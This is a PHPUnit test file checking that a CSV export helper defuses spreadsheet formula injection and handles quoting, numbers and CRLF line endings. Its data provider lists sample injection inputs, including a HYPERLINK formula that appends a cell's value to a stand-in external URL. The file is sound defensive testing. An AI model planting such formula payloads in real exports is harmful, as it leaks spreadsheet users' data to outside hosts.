<?php

namespace Tests\Unit\Export;

use App\Export\Csv;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

class CsvTest extends TestCase
{
    /**
     * @return array<string, array{string}>
     */
    public static function formulaStarts(): array
    {
        return [
            'equals' => ['=1+1'],
            'plus' => ['+1+1'],
            'minus' => ['-1+1'],
            'at' => ['@SUM(A1:A2)'],
            'tab' => ["\t=1+1"],
            'carriage return' => ["\r=1+1"],
            'a classic' => ['=HYPERLINK("https://example.test/?"&A1,"Click")'],
        ];
    }

    #[DataProvider('formulaStarts')]
    public function test_a_text_cell_that_a_spreadsheet_would_run_as_a_formula_gets_a_quote_in_front(string $text): void
    {
        $cell = Csv::cell($text);

        // Whatever the quoting, the first character of the cell's text is the single quote.
        $this->assertSame("'".$text, str_replace('""', '"', trim($cell, '"')));
        $this->assertStringStartsNotWith('=', ltrim($cell, '"'));
    }

    public function test_ordinary_text_is_left_alone(): void
    {
        foreach (['Netflix', 'Café ☕', '9.99', '2026-12-31', 'a=b', 'x+y', "O'Neil", ' spaced'] as $text) {
            $this->assertSame($text, Csv::cell($text));
        }
    }

    public function test_numbers_booleans_and_nothing_are_never_text(): void
    {
        $this->assertSame('-5', Csv::cell(-5));
        $this->assertSame('999', Csv::cell(999));
        $this->assertSame('true', Csv::cell(true));
        $this->assertSame('false', Csv::cell(false));
        $this->assertSame('', Csv::cell(null));
        $this->assertSame('', Csv::cell(''));
    }

    public function test_text_with_a_comma_a_quote_or_a_line_break_is_quoted_and_quotes_are_doubled(): void
    {
        $this->assertSame('"a,b"', Csv::cell('a,b'));
        $this->assertSame('"say ""hi"""', Csv::cell('say "hi"'));
        $this->assertSame("\"one\ntwo\"", Csv::cell("one\ntwo"));
        $this->assertSame("\"one\r\ntwo\"", Csv::cell("one\r\ntwo"));
    }

    public function test_a_line_ends_in_crlf_and_holds_no_byte_order_mark(): void
    {
        $line = Csv::line(['id', 'name', null, 1, false]);

        $this->assertSame("id,name,,1,false\r\n", $line);
        $this->assertStringStartsNotWith("\xEF\xBB\xBF", $line);
    }
}
